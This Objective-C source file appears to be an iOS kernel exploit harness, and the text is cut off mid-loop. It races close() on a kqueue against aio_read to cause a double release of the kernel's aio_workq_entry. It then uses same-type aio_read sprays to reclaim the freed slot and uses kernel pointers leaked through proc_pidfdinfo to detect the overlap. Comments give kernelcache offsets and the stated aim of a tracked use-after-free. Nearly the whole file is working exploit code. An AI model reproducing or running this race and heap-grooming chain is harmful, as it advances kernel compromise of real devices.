//
//  P205AioReclaimAlias.m — AIO `aio_workq_entry` double-release: IN-TYPE reclaim + kqext_sdata oracle.
//
//  Mechanism facts (verified on 23F77 kernelcache, note 297 §J):
//    - `aio_workq_entry` (`awe`) is a 0xb8-byte struct in the PER-SITE kalloc_type zone
//      `site.aio_workq_entry` (0xc0-byte slots) -> CROSS-TYPE sprays (NECP, OSData, kmsg) cannot
//      reclaim a freed `awe` slot. ONLY new `awe` allocations (aio_read / lio_listio) reclaim it.
//    - `awe+0x2c` is `os_refcnt` initialized to 1 by the constructor (0xfffffff00a286f80).
//      The release path (0xfffffff00a285fe8) decrements it: old==1 -> free routine 0xfffffff00a285e94
//      (panics only if enqueued: [awe+8]/[awe+0x18] != 0); old==0 -> os_refcnt underflow panic.
//    - `t8`/`aio_uaf` trigger: an `aiocb` is reused while a closer thread races close(kq) on the
//      kqueue fd named in sigev_signo; on EAGAIN the request's `awe` is released, while knote state
//      survives on the kqueue reachable via the dup'd fd `keep`. `close(keep)` later drains that
//      knote and performs the SECOND release.
//    - `proc_pidfdinfo(getpid(), kq_fd, PROC_PIDFDKQUEUE_EXTINFO=9, ...)` (from P063) echoes per-knote
//      `sdata` (a kernel pointer in the `awe` neighborhood / object) and `udata`. Used here READ-ONLY
//      to (a) log the exact `sdata` values on `keep` immediately BEFORE `close(keep)`, so any
//      subsequent panic's `rc` can be compared to logged addresses, and (b) detect slot overlap
//      between stale knotes on `keep` and fresh in-type `awe` spray knotes BEFORE `close(keep)`.
//
//  ARM LAW: Stage 1 (the race) requires Documents/p205_arm.txt AND absence of p205_noarm.txt.
//  One tap per force-quit. hasKread is NO by construction (never reads/writes kernel addresses;
//  proc_pidfdinfo on our own kqueue fds is an Apple-provided API). Log: Documents/p205_aio_log.txt.
//

#import "P205AioReclaimAlias.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <aio.h>
#import <errno.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <pthread.h>
#import <signal.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/event.h>
#import <sys/stat.h>
#import <sys/syscall.h>
#import <unistd.h>

#ifndef SIGEV_KEVENT
#define SIGEV_KEVENT 4
#endif
#ifndef PROC_PIDFDKQUEUE_EXTINFO
#define PROC_PIDFDKQUEUE_EXTINFO 9
#endif
#ifndef SYS_aio_read
#define SYS_aio_read 281
#endif

extern int proc_pidfdinfo(int pid, int fd, int flavor, void *buffer, int buffersize);

#define P205_BUILD @"p205-awe-in-type-reclaim-v2-knoteoracle"

struct p205_kevent_qos {
    uint64_t ident;
    int16_t filter;
    uint16_t flags;
    int32_t qos;
    uint64_t udata;
    uint32_t fflags;
    uint32_t xflags;
    int64_t data;
    uint64_t ext[4];
};

struct p205_kqext {
    struct p205_kevent_qos kev;
    uint64_t sdata;
    int status;
    int sfflags;
    uint64_t reserved[2];
};

static int g_p205_lfd = -1;
static void p205_log(NSString *s) {
    if (!s) return;
    const char *c = s.UTF8String;
    if (g_p205_lfd >= 0 && c) {
        write(g_p205_lfd, c, strlen(c));
        write(g_p205_lfd, "\n", 1);
        fsync(g_p205_lfd);
        fcntl(g_p205_lfd, F_FULLFSYNC);   /* flash commit — survives kernel panic */
    }
}

static void p205_pin(int tag) {
    thread_t t = mach_thread_self();
    thread_affinity_policy_data_t p = { .affinity_tag = tag };
    thread_policy_set(t, THREAD_AFFINITY_POLICY, (thread_policy_t)&p, THREAD_AFFINITY_POLICY_COUNT);
    mach_port_deallocate(mach_task_self(), t);
}

/* Read-only kqext_sdata harvest on ONE fd. Returns count of EVFILT_AIO (-3) knotes with kernel sdata.
 * Writes up to maxOut sdata values and up to maxOut udata tags. */
static int p205_harvest_sdata(int kqfd, uint64_t *outSdata, uint64_t *outUdata, int maxOut, int *totalKev) {
    if (kqfd < 0) return 0;
    enum { CAP = 128 };
    struct p205_kqext infos[CAP];
    memset(infos, 0, sizeof(infos));
    errno = 0;
    int ret = proc_pidfdinfo(getpid(), kqfd, PROC_PIDFDKQUEUE_EXTINFO, infos, (int)sizeof(infos));
    if (ret <= 0) { if (totalKev) *totalKev = 0; return 0; }
    int count = ret;
    if (count > CAP) count = CAP;
    int n = 0, tot = 0;
    for (int i = 0; i < count; i++) {
        if (infos[i].kev.filter != -3) continue;
        tot++;
        uint64_t sd = infos[i].sdata;
        if (sd >= 0xffff000000000000ULL) {
            if (outSdata && n < maxOut) {
                outSdata[n] = sd;
                if (outUdata) outUdata[n] = infos[i].kev.udata;
            }
            n++;
        }
    }
    if (totalKev) *totalKev = tot;
    return n > maxOut ? maxOut : n;
}

static int p205_do_aio_read(struct aiocb *cb) {
    errno = 0;
    int rc = aio_read(cb);
    if (rc != 0 && errno == EINVAL) {
        errno = 0;
        rc = (int)syscall(SYS_aio_read, cb);
    }
    return rc;
}

static void p205_fill_file_cb(struct aiocb *cb, int fd, void *buf, size_t nb, int sigev, int kq, uint64_t tag) {
    memset(cb, 0, sizeof(*cb));
    cb->aio_fildes = fd;
    cb->aio_buf = buf;
    cb->aio_nbytes = nb;
    cb->aio_offset = 0;
    cb->aio_sigevent.sigev_notify = sigev;
    if (sigev == SIGEV_KEVENT) {
        cb->aio_sigevent.sigev_signo = kq;   /* Darwin: kqueue fd goes in sigev_signo */
        cb->aio_sigevent.sigev_value.sival_ptr = (void *)(uintptr_t)tag;
    }
}

/* Safe non-blocking reap: never calls aio_return on an in-progress request. */
static void p205_reap_safe(struct aiocb *cb, int fd) {
    (void)aio_cancel(fd, cb);
    int e = EINPROGRESS;
    for (int i = 0; i < 200; i++) {
        errno = 0;
        e = aio_error(cb);
        if (e != EINPROGRESS) break;
        usleep(100);
    }
    if (e != EINPROGRESS && e != EINVAL) (void)aio_return(cb);
}

static volatile int g_p205_closer_go = 0;
static volatile int g_p205_closer_done = 0;
static volatile int g_p205_closer_stop = 0;
static volatile int32_t g_p205_target_fd = -1;

/* Atomic claim of the target fd value: winner (main or closer) gets the fd to close, loser gets -1.
 * Eliminates any double-close of a recycled fd number (v1 hazard). */
static int p205_claim_target_fd(int fd) {
    int32_t expected = (int32_t)fd;
    if (__sync_bool_compare_and_swap(&g_p205_target_fd, expected, -1)) return fd;
    return -1;
}

static void *p205_closer_fn(void *unused) {
    (void)unused;
    p205_pin(3);
    for (;;) {
        if (g_p205_closer_stop) return NULL;
        if (g_p205_closer_go) {
            int fd = p205_claim_target_fd(g_p205_target_fd);
            if (fd >= 0) {
                close(fd);
                __sync_add_and_fetch(&g_p205_closer_done, 1);
            }
            __sync_lock_test_and_set(&g_p205_closer_go, 0);
        }
    }
}

static volatile int g_p205h_churn_stop = 0;
static int g_p205h_churn_file = -1;

static void *p205h_churn_thread(void *unused) {
    (void)unused;
    struct aiocb *cb = calloc(1, sizeof(struct aiocb));
    char lbuf[64];
    int rounds = 0;
    while (!g_p205h_churn_stop && rounds < 4000) {
        memset(lbuf, 0, sizeof lbuf);
        p205_fill_file_cb(cb, g_p205h_churn_file, lbuf, 1, SIGEV_NONE, 0, 0);
        if (p205_do_aio_read(cb) == 0) {
            for (int k = 0; k < 2000; k++) {
                if (aio_error(cb) != EINPROGRESS) break;
            }
            if (aio_error(cb) != EINPROGRESS) (void)aio_return(cb);
        }
        rounds++;
    }
    free(cb);
    return NULL;
}

/* Return count of knotes on kqfd whose sdata == target, via read-only proc_pidfdinfo. */
static int p205h_count_sdata(int kqfd, uint64_t target) {
    if (kqfd < 0) return 0;
    uint64_t sd[128], ud[128];
    int n = p205_harvest_sdata(kqfd, sd, ud, 128, NULL);
    int hits = 0;
    for (int i = 0; i < n; i++) if (sd[i] == target) hits++;
    return hits;
}

@implementation P205AioReclaimAlias

+ (NSString *)tap {
    static BOOL s_ranOnce = NO;
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"/tmp";
    NSString *lp = [docs stringByAppendingPathComponent:@"p205_aio_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_TRUNC | O_WRONLY, 0644);
    g_p205_lfd = lfd;
    p205_log([NSString stringWithFormat:@"=== p205 session %@ BUILD %@ ===", LabLocalMilitaryNow() ?: @"?", P205_BUILD]);
    p205_log([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?", [LabDeviceProfile osversion] ?: @"?"]);
    p205_log(@"AIO in-type reclaim + kqext_sdata oracle (clean-room from binary RE + our P063/p099 lineages). One tap per force-quit. hasKread stays NO (reads only our own kqueue info via proc_pidfdinfo).");

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *armPath = [docs stringByAppendingPathComponent:@"p205_arm.txt"];
    NSString *killPath = [docs stringByAppendingPathComponent:@"p205_noarm.txt"];
    BOOL killSw = [fm fileExistsAtPath:killPath];
    BOOL arm = !killSw && [fm fileExistsAtPath:armPath];

    /* Backing regular file (128 KB, fsync'd) — regular files complete quickly (no FIFO hang risk). */
    NSString *fp = [docs stringByAppendingPathComponent:@"p205_backing.bin"];
    int file = open(fp.fileSystemRepresentation, O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (file < 0) { p205_log([NSString stringWithFormat:@"STOP backing open errno=%d", errno]); if (lfd >= 0) close(lfd); return @"p205: backing open failed"; }
    uint8_t *wbuf = malloc(131072);
    if (wbuf) { memset(wbuf, 0x61, 131072); if (write(file, wbuf, 131072) != 131072) {} fsync(file); }
    void *rbuf = malloc(4096);
    if (rbuf) memset(rbuf, 0, 4096);

    /* ---- S0: read-only oracle validation on a live kqueue (always runs, safe) ---- */
    int kq0 = kqueue();
    if (kq0 < 0) {
        p205_log([NSString stringWithFormat:@"STOP kqueue() failed errno=%d", errno]);
        close(file); if (lfd >= 0) close(lfd); return @"p205: kqueue failed";
    }
    struct aiocb *cb0 = calloc(1, sizeof(struct aiocb));
    uint64_t tag0 = 0xD205000000000001ULL;
    p205_fill_file_cb(cb0, file, rbuf, 64, SIGEV_KEVENT, kq0, tag0);
    int rc0 = p205_do_aio_read(cb0);
    int err0 = errno;
    usleep(60000);
    uint64_t sd0[64], ud0[64];
    int n0 = p205_harvest_sdata(kq0, sd0, ud0, 64, NULL);
    p205_log([NSString stringWithFormat:@"[S0] oracle check: aio_read rc=%d err=%d, EVFILT_AIO knotes with kernel sdata = %d", rc0, err0, n0]);
    for (int i = 0; i < n0 && i < 4; i++) {
        p205_log([NSString stringWithFormat:@"   knote udata=0x%llx sdata=0x%llx %@", (unsigned long long)ud0[i], (unsigned long long)sd0[i],
                  ud0[i] == tag0 ? @"<-- OUR TAG echoed" : @""]);
    }
    p205_log([NSString stringWithFormat:@"[S0] verdict: %@ (sdata is the kernel pointer echoed per EVFILT_AIO knote via proc_pidfdinfo; read-only).",
              n0 > 0 ? @"ORACLE LIVE" : @"no sdata on this kqueue (knotes already drained or no sdata exposed)"]);
    if (cb0) { p205_reap_safe(cb0, file); free(cb0); }
    close(kq0);

    if (killSw) {
        p205_log(@"p205_noarm.txt PRESENT — Stage 1 skipped per kill-switch law. hasKread=NO.");
        close(file); free(wbuf); free(rbuf);
        if (lfd >= 0) close(lfd);
        return @"p205: unarmed/kill-switch (Stage S0 oracle above)";
    }
    if (!arm) {
        p205_log(@"[gate] p205_arm.txt ABSENT — Stage 1 (race + in-type reclaim) not run. Arm via Armory/p205_arm.txt and force-quit before tapping. hasKread=NO.");
        close(file); free(wbuf); free(rbuf);
        if (lfd >= 0) close(lfd);
        return @"p205: unarmed S0 done (p205_arm.txt needed for Stage 1)";
    }
    if (s_ranOnce) {
        p205_log(@"ALREADY RAN THIS PROCESS — one tap per force-quit law. Force-quit and relaunch to re-tap.");
        close(file); free(wbuf); free(rbuf);
        if (lfd >= 0) close(lfd);
        return @"p205: already ran this process — force-quit first";
    }
    s_ranOnce = YES;

    /* ---- S1 v2: faithful `aio-uaf-v5b` trigger cadence (proven 26.5 panic at it=45 close(keep), 21:48:04)
     * with the 84530 `sdata` oracle on `keep` right before EVERY close(keep), and a small budget-safe
     * in-type `awe` reclaim probe ONLY when `keep` actually holds knotes.
     *
     * Why v1 died on round 0 (verified on 23F77 binary + device log):
     *   - Per-process active AIO budget (`proc+0x47c` vs limit at 0xfffffff00a890720) is 8.
     *   - v1 sprayed 64 back-to-back `aio_read`s in one tight loop -> 6 filled budget and 58 failed
     *     transient EAGAIN; then v1 reaped spray and closed `keep` which had 0 knotes -> no-op put, stop.
     *   - `aio-uaf-v5b` never sprayed 64 `awe`s: it ran occupant+racer `EAGAIN` 46 times in a row with
     *     churn between race and close(keep), accumulating the dangling-knote/freed-`awe` condition.
     *   - `sdata` in PROC_PIDFDKQUEUE_EXTINFO is `kn_sdata` = `entryp` (`awe` kernel address, CVE-2026-84530
     *     live on 23F77). It persists in `kn_sdata` while the knote is attached even after `awe` free —
     *     so pre-close `sdata` on `keep` is the exact address list of `awe` slots `close(keep)` will touch. */

    g_p205_closer_stop = 0;
    pthread_t closer;
    if (pthread_create(&closer, NULL, p205_closer_fn, NULL) != 0) {
        p205_log(@"STOP closer thread create failed");
        close(file); free(wbuf); free(rbuf); if (lfd >= 0) close(lfd);
        return @"p205: closer create failed";
    }

    struct aiocb *occ = calloc(1, sizeof(struct aiocb));
    int rounds = 120;
    int eagainHits = 0, roundsWithKeepAtClose = 0, overlapEvents = 0, occFails = 0, otherRc = 0;
    BOOL stopClean = NO;
    uint64_t allKeepSd[32]; int nAllKeepSd = 0;
    (void)allKeepSd; (void)nAllKeepSd;

    for (int r = 0; r < rounds && !stopClean; r++) {
        if (r > 0 && [fm fileExistsAtPath:killPath]) {
            p205_log([NSString stringWithFormat:@"[S1] p205_noarm.txt created mid-run at round %d — clean stop.", r]);
            stopClean = YES; break;
        }

        /* 1. Occupant SIGEV_NONE aio_read on `occ` (identical to v4_fill_none). */
        p205_fill_file_cb(occ, file, rbuf, 1, SIGEV_NONE, 0, 0);
        if (p205_do_aio_read(occ) != 0) {
            occFails++;
            p205_reap_safe(occ, file);
            if (occFails % 16 == 1) p205_log([NSString stringWithFormat:@"[r%d] occupant aio_read failed errno=%d (occFails=%d)", r, errno, occFails]);
            usleep(2000);
            continue;
        }

        int kq = kqueue();
        if (kq < 0) { p205_reap_safe(occ, file); continue; }
        int keep = dup(kq);
        if (keep < 0) { close(kq); p205_reap_safe(occ, file); continue; }

        /* 2. Race: CAS-claimable target fd so only ONE thread ever calls close(kq). */
        g_p205_closer_go = 0;
        g_p205_closer_done = 0;
        __sync_lock_test_and_set(&g_p205_target_fd, (int32_t)kq);
        __sync_synchronize();
        __sync_lock_test_and_set(&g_p205_closer_go, 1);

        p205_fill_file_cb(occ, file, rbuf, 1, SIGEV_KEVENT, kq, 0xD205A1000000ULL | (uint64_t)r);
        int rc = p205_do_aio_read(occ);
        int saved = errno;

        __sync_lock_test_and_set(&g_p205_closer_go, 0);
        /* Give a claimed closer a brief moment to finish its close() before we reuse anything. */
        for (int s = 0; s < 500 && g_p205_closer_done == 0; s++) usleep(20);
        int mine = p205_claim_target_fd(kq);
        if (mine >= 0) close(mine);   /* main closes only if closer did not claim it */

        uint64_t postSd[64], postUd[64];
        int nPost = p205_harvest_sdata(keep, postSd, postUd, 64, NULL);
        if (rc == 0) otherRc++; else if (saved != EAGAIN) otherRc++;

        /* 3. Reap occupant (`aio_error != EINPROGRESS` before `aio_return` so never blocks). */
        p205_reap_safe(occ, file);

        if (!(rc != 0 && saved == EAGAIN)) {
            close(keep);
            if (r < 12 || r % 16 == 0 || nPost > 0)
                p205_log([NSString stringWithFormat:@"[r%d] non-EAGAIN race rc=%d err=%d postRaceKeepSdata=%d (otherRc so far=%d)", r, rc, saved, nPost, otherRc]);
            continue;
        }

        eagainHits++;

        /* 4. Proven inter-phase churn window (v5 lineage ran VT + APFS churn + witness here before close(keep)). */
        char cp[512];
        for (int i = 0; i < 16; i++) {
            snprintf(cp, sizeof cp, "%s/.p205_churn_%d_%d", docs.fileSystemRepresentation, (int)getpid(), i);
            int cfd = open(cp, O_CREAT | O_RDWR | O_TRUNC, 0600);
            if (cfd >= 0) { ssize_t w = write(cfd, "x", 1); (void)w; close(cfd); }
            unlink(cp);
        }
        /* Small budget-clean in-type zone churn (SIGEV_NONE + safe reap -> frees its own awe via aio_return). */
        for (int i = 0; i < 2; i++) {
            struct aiocb cbz;
            p205_fill_file_cb(&cbz, file, rbuf, 8, SIGEV_NONE, 0, 0);
            if (p205_do_aio_read(&cbz) == 0) p205_reap_safe(&cbz, file);
        }
        usleep(15000);

        /* 5. Harvest `keep` sdata RIGHT BEFORE the second put (close(keep)). */
        uint64_t preSd[64], preUd[64];
        int nPre = p205_harvest_sdata(keep, preSd, preUd, 64, NULL);
        if (nPre > 0) {
            roundsWithKeepAtClose++;
            p205_log([NSString stringWithFormat:@"[r%d] PRE-2ND-PUT keep=%d knotesWithSdata=%d (postRace=%d, eagainHits=%d):", r, keep, nPre, nPost, eagainHits]);
            for (int i = 0; i < nPre && i < 8; i++)
                p205_log([NSString stringWithFormat:@"    keep[%d] udata=0x%llx sdata(awe)=0x%llx", i, (unsigned long long)preUd[i], (unsigned long long)preSd[i]]);
        } else if (r < 8 || r % 16 == 0) {
            p205_log([NSString stringWithFormat:@"[r%d] EAGAIN window HIT — pre-close keepSdata=0 (close(keep) has no knote target). eagainHits=%d", r, eagainHits]);
        }

        /* 6. Budget-safe in-type reclaim probe ONLY when `keep` holds knotes (<=4 fresh `awe`s, never 64). */
        if (nPre > 0) {
            enum { VSPRAY = 4 };
            int vskq[VSPRAY];
            for (int i = 0; i < VSPRAY; i++) vskq[i] = kqueue();
            struct aiocb vcb[VSPRAY];
            int vOk = 0, vFailErr = 0;
            for (int i = 0; i < VSPRAY; i++) {
                if (vskq[i] < 0) continue;
                p205_fill_file_cb(&vcb[i], file, rbuf, 8, SIGEV_KEVENT, vskq[i], 0xD205B2000000ULL | ((uint64_t)r << 8) | (uint64_t)i);
                if (p205_do_aio_read(&vcb[i]) == 0) vOk++;
                else vFailErr = errno;
            }
            usleep(20000);
            uint64_t newSd[16], newUd[16];
            int nNew = 0;
            for (int i = 0; i < VSPRAY; i++) {
                uint64_t tS[8], tU[8];
                int nn = p205_harvest_sdata(vskq[i], tS, tU, 8, NULL);
                for (int j = 0; j < nn && nNew < 16; j++) { newSd[nNew] = tS[j]; newUd[nNew] = tU[j]; nNew++; }
            }
            int overlaps = 0;
            uint64_t ovVal[16], ovTag[16];
            for (int i = 0; i < nPre; i++) {
                for (int j = 0; j < nNew; j++) {
                    if (preSd[i] == newSd[j]) {
                        int dupf = 0;
                        for (int k = 0; k < overlaps; k++) if (ovVal[k] == preSd[i]) dupf = 1;
                        if (!dupf && overlaps < 16) { ovVal[overlaps] = preSd[i]; ovTag[overlaps] = newUd[j]; overlaps++; }
                    }
                }
            }
            p205_log([NSString stringWithFormat:@"  [r%d-intype] <=4 spray ok=%d failErr=%d spraySdata=%d OVERLAP=%d", r, vOk, vFailErr, nNew, overlaps]);
            for (int k = 0; k < overlaps; k++)
                p205_log([NSString stringWithFormat:@"  OVERLAP awe=0x%llx sprayKnoteUdata=0x%llx", (unsigned long long)ovVal[k], (unsigned long long)ovTag[k]]);

            if (overlaps > 0) {
                overlapEvents++;
                p205_log([NSString stringWithFormat:@"[r%d] SECOND PUT close(keep=%d) WITH OVERLAP — dropping 1 ref on aliased awe slot. Leaving spray kqueues untouched.", r, keep]);
                close(keep); keep = -1;
                /* Clean up only non-overlapping spray entries' budget? Do NOT touch spray kqueues — leave to force-quit. */
                for (int i = 0; i < VSPRAY; i++) vskq[i] = -1;   /* intentionally leaked until force-quit */
                p205_log([NSString stringWithFormat:@"[r%d] SURVIVED overlap close(keep) — primitive receipt logged, clean stop to preserve process.", r]);
                stopClean = YES;
                break;
            }

            /* No overlap: reap vcb where not in progress, close spray kqueues, then close(keep) as 2nd put. */
            for (int i = 0; i < VSPRAY; i++) {
                int e = aio_error(&vcb[i]);
                if (e != EINPROGRESS) (void)aio_return(&vcb[i]);
                if (vskq[i] >= 0) close(vskq[i]);
            }
        }

        /* 7. The second put itself. */
        close(keep); keep = -1;
        if (nPre > 0)
            p205_log([NSString stringWithFormat:@"  SURVIVED close(keep) r%d after %d pre-close knotes (SURVIVED with dangling/reclaimed target — keep going).", r, nPre]);
    }

    g_p205_closer_stop = 1;
    __sync_lock_test_and_set(&g_p205_closer_go, 0);
    pthread_join(closer, NULL);

    p205_log([NSString stringWithFormat:@"=== p205 v2 SUMMARY: roundsWithEAGAIN=%d roundsWithKeepKnotesBeforeClose=%d overlapEvents=%d otherRaceRc=%d occFails=%d cleanStop=%d ===",
              eagainHits, roundsWithKeepAtClose, overlapEvents, otherRc, occFails, (int)stopClean]);
    if (roundsWithKeepAtClose == 0) {
        p205_log(@"No pre-close knotes on `keep` in any EAGAIN round: the race's EAGAIN cleanup detached its knote. Next step (if unpanicked): check `p84530_aio_kqueue_log.txt` and v5b's exact VT-churn timing (1 s/iter).");
    }
    close(file);
    free(wbuf); free(rbuf); free(occ);
    if (lfd >= 0) close(lfd);
    g_p205_lfd = -1;
    return [NSString stringWithContentsOfFile:lp encoding:NSUTF8StringEncoding error:nil] ?: @"p205 ran (log p205_aio_log.txt)";
}


/* p205h: self-contained overlap hunt (exact p205 v2 recipe that hit OVERLAP=1 on r6 live)
 * followed by measured refcount-debt -> dangling-knote -> slot reclaim -> tracked 3rd-put chain.
 * Arm: Documents/p205h_arm.txt; kill: Documents/p205h_noarm.txt (or p205_noarm.txt mid-run). One tap/process.
 * Unarmed tap runs ONLY benign Test C (kevent lifecycle calibration on a normal live AIO knote) + fd scan.
 * Log: Documents/p205h_log.txt (fsync per line). hasKread stays NO by construction. */
+ (NSString *)tapStage2 {
    static BOOL s_p205h_ranOnce = NO;
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"/tmp";
    NSString *lp = [docs stringByAppendingPathComponent:@"p205h_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_TRUNC | O_WRONLY, 0644);
    g_p205_lfd = lfd;
    int dirfd = open(docs.fileSystemRepresentation, O_RDONLY);
    if (dirfd >= 0) { fsync(dirfd); close(dirfd); }   /* persist APFS directory entry so log survives panic */
    p205_log([NSString stringWithFormat:@"=== p205h session %@ BUILD p205h-stage2-v2-dirfsync-leakunsafe-closeonlyoverlap ===", LabLocalMilitaryNow() ?: @"?"]);
    p205_log([NSString stringWithFormat:@"machine %@ os %@  hasKread=NO  purpose: turn p205 overlap into tracked dangling-knote UAF on one awe slot", [LabDeviceProfile machine] ?: @"?", [LabDeviceProfile osversion] ?: @"?"]);

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *armPath = [docs stringByAppendingPathComponent:@"p205h_arm.txt"];
    NSString *killPath = [docs stringByAppendingPathComponent:@"p205h_noarm.txt"];
    BOOL killSw = [fm fileExistsAtPath:killPath] || [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p205_noarm.txt"]];
    BOOL arm = !killSw && [fm fileExistsAtPath:armPath];

    NSString *fp = [docs stringByAppendingPathComponent:@"p205h_backing.bin"];
    int file = open(fp.fileSystemRepresentation, O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (file < 0) { p205_log([NSString stringWithFormat:@"STOP backing open errno=%d", errno]); if (lfd >= 0) close(lfd); return @"p205h: backing open failed"; }
    { int dfd = open(docs.fileSystemRepresentation, O_RDONLY); if (dfd >= 0) { fsync(dfd); close(dfd); } }
    void *wbuf = malloc(131072);
    if (wbuf) { memset(wbuf, 0x61, 131072); if (write(file, wbuf, 131072) != 131072) {} fsync(file); }
    free(wbuf);
    void *rbuf = calloc(1, 4096);

    /* ---- Test C (benign, read-only + normal AIO): does non-blocking kevent() leave AIO knote attached? ---- */
    p205_log(@"[TestC] benign kevent lifecycle calibration on a NORMAL live SIGEV_KEVENT AIO (no race)...");
    int kqCal = kqueue();
    struct aiocb *cbCal = calloc(1, sizeof(struct aiocb));
    int nBeforeCal = 0, nAfterCal = 0, kretCal = -1, kerrCal = 0;
    if (kqCal >= 0) {
        p205_fill_file_cb(cbCal, file, rbuf, 1, SIGEV_KEVENT, kqCal, 0xD205CA1100000001ULL);
        int rcCal = p205_do_aio_read(cbCal);
        usleep(20000);
        nBeforeCal = p205_harvest_sdata(kqCal, NULL, NULL, 0, NULL);
        struct kevent kevOut[8];
        struct timespec tsZero = {0, 0};
        errno = 0;
        kretCal = kevent(kqCal, NULL, 0, kevOut, 8, &tsZero);
        kerrCal = errno;
        usleep(5000);
        nAfterCal = p205_harvest_sdata(kqCal, NULL, NULL, 0, NULL);
        p205_log([NSString stringWithFormat:@"[TestC] aio_read rc=%d; sdata knotes before=%d, after non-blocking kevent=%d (kevent ret=%d errno=%d)", rcCal, nBeforeCal, nAfterCal, kretCal, kerrCal]);
        close(kqCal);   /* normal live W: safe in both branches (see RE notes) */
        p205_log(@"[TestC] SURVIVED close(kqCal) cleanup after calibration.");
    }
    BOOL keventKeepsKnote = (nBeforeCal > 0 && nAfterCal >= nBeforeCal);
    p205_log([NSString stringWithFormat:@"[TestC] verdict: kevent on AIO %@ after delivery", keventKeepsKnote ? @"KEEPS KNOTE ATTACHED (kevent drains doneq ref, knote ref remains)" : @"DETACHES KNOTE (or knote absent)"]);

    if (!arm || killSw) {
        p205_log([NSString stringWithFormat:@"[gate] unarmed=%d killSw=%d — Stage R overlap + Stage D not run (only benign Test C above). Create Documents/p205h_arm.txt and force-quit to arm.", (int)!arm, (int)killSw]);
        close(file); free(rbuf); free(cbCal);
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return keventKeepsKnote ? @"p205h unarmed: TestC kevent KEEPS knote attached (log p205h_log.txt)" : @"p205h unarmed: TestC kevent detaches (log p205h_log.txt)";
    }
    if (s_p205h_ranOnce) {
        p205_log(@"ALREADY RAN p205h THIS PROCESS — one tap per force-quit law.");
        close(file); free(rbuf); free(cbCal);
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return @"p205h: already ran this process — force-quit first";
    }
    s_p205h_ranOnce = YES;

    /* ---- Overlap hunt (identical proven p205 v2 loop, stops at first OVERLAP) ---- */
    p205_pin(7);
    pthread_t closer;
    g_p205_closer_stop = 0;
    if (pthread_create(&closer, NULL, p205_closer_fn, NULL) != 0) {
        p205_log(@"STOP closer create failed");
        close(file); free(rbuf); free(cbCal); if (lfd >= 0) close(lfd);
        return @"p205h: closer create failed";
    }

    struct aiocb *occ = calloc(1, sizeof(struct aiocb));
    int rounds = 60, eagainHits = 0, overlapRound = -1;
    uint64_t X = 0;              /* overlapping awe slot address (sdata) */
    uint64_t overlapNewTag = 0;  /* udata of fresh spray knote at X */
    int vskq[4] = { -1, -1, -1, -1 };
    int kqT = -1;                /* vskq fd that holds the knote with sdata == X */
    int leakedKeepFds[96]; int nLeakedKeeps = 0;   /* intentionally kept open so no un-overlapped 2nd put fires */
    int leakedSprayFds[384]; int nLeakedSpray = 0;

    for (int r = 0; r < rounds; r++) {
        if ([fm fileExistsAtPath:killPath]) { p205_log([NSString stringWithFormat:@"[hunt] kill switch at r%d — clean stop", r]); break; }
        p205_fill_file_cb(occ, file, rbuf, 1, SIGEV_NONE, 0, 0);
        if (p205_do_aio_read(occ) != 0) { p205_reap_safe(occ, file); usleep(2000); continue; }

        int kq = kqueue();
        if (kq < 0) { p205_reap_safe(occ, file); continue; }
        int keep = dup(kq);
        if (keep < 0) { close(kq); p205_reap_safe(occ, file); continue; }

        g_p205_closer_go = 0; g_p205_closer_done = 0;
        __sync_lock_test_and_set(&g_p205_target_fd, (int32_t)kq);
        __sync_synchronize();
        __sync_lock_test_and_set(&g_p205_closer_go, 1);
        p205_fill_file_cb(occ, file, rbuf, 1, SIGEV_KEVENT, kq, 0xD205A1000000ULL | (uint64_t)r);
        int rc = p205_do_aio_read(occ);
        int saved = errno;
        __sync_lock_test_and_set(&g_p205_closer_go, 0);
        for (int s = 0; s < 500 && g_p205_closer_done == 0; s++) usleep(20);
        int mine = p205_claim_target_fd(kq);
        if (mine >= 0) close(mine);

        p205_reap_safe(occ, file);
        if (!(rc != 0 && saved == EAGAIN)) { close(keep); continue; }
        eagainHits++;

        /* compact proven inter-phase churn window */
        char cp[512];
        for (int i = 0; i < 16; i++) {
            snprintf(cp, sizeof cp, "%s/.p205h_churn_%d_%d", docs.fileSystemRepresentation, (int)getpid(), i);
            int cfd = open(cp, O_CREAT | O_RDWR | O_TRUNC, 0600);
            if (cfd >= 0) { ssize_t w = write(cfd, "x", 1); (void)w; close(cfd); }
            unlink(cp);
        }
        for (int i = 0; i < 2; i++) {
            struct aiocb cbz;
            p205_fill_file_cb(&cbz, file, rbuf, 8, SIGEV_NONE, 0, 0);
            if (p205_do_aio_read(&cbz) == 0) p205_reap_safe(&cbz, file);
        }
        usleep(15000);

        uint64_t preSd[64], preUd[64];
        int totKevPre = 0;
        int nPre = p205_harvest_sdata(keep, preSd, preUd, 64, &totKevPre);
        if (totKevPre == 0) {
            if (r < 8 || r % 16 == 0) p205_log([NSString stringWithFormat:@"[r%d] EAGAIN pre-close keep EVFILT_AIO knotes=0 (close is guaranteed no-op)", r]);
            close(keep);
            continue;
        }
        if (nPre == 0) p205_log([NSString stringWithFormat:@"[r%d] keep has totKev=%d but 0 kernel-band sdata — treating as live knotes (will leak unless overlap)", r, totKevPre]);
        p205_log([NSString stringWithFormat:@"[r%d] pre-close keep knotesWithSdata=%d firstSdata=0x%llx", r, nPre, (unsigned long long)preSd[0]]);

        /* <=4 in-type spray */
        int vq[4]; for (int i = 0; i < 4; i++) vq[i] = kqueue();
        struct aiocb *vcb = calloc(4, sizeof(struct aiocb));   /* heap, intentionally never freed */
        int vOk = 0;
        for (int i = 0; i < 4; i++) {
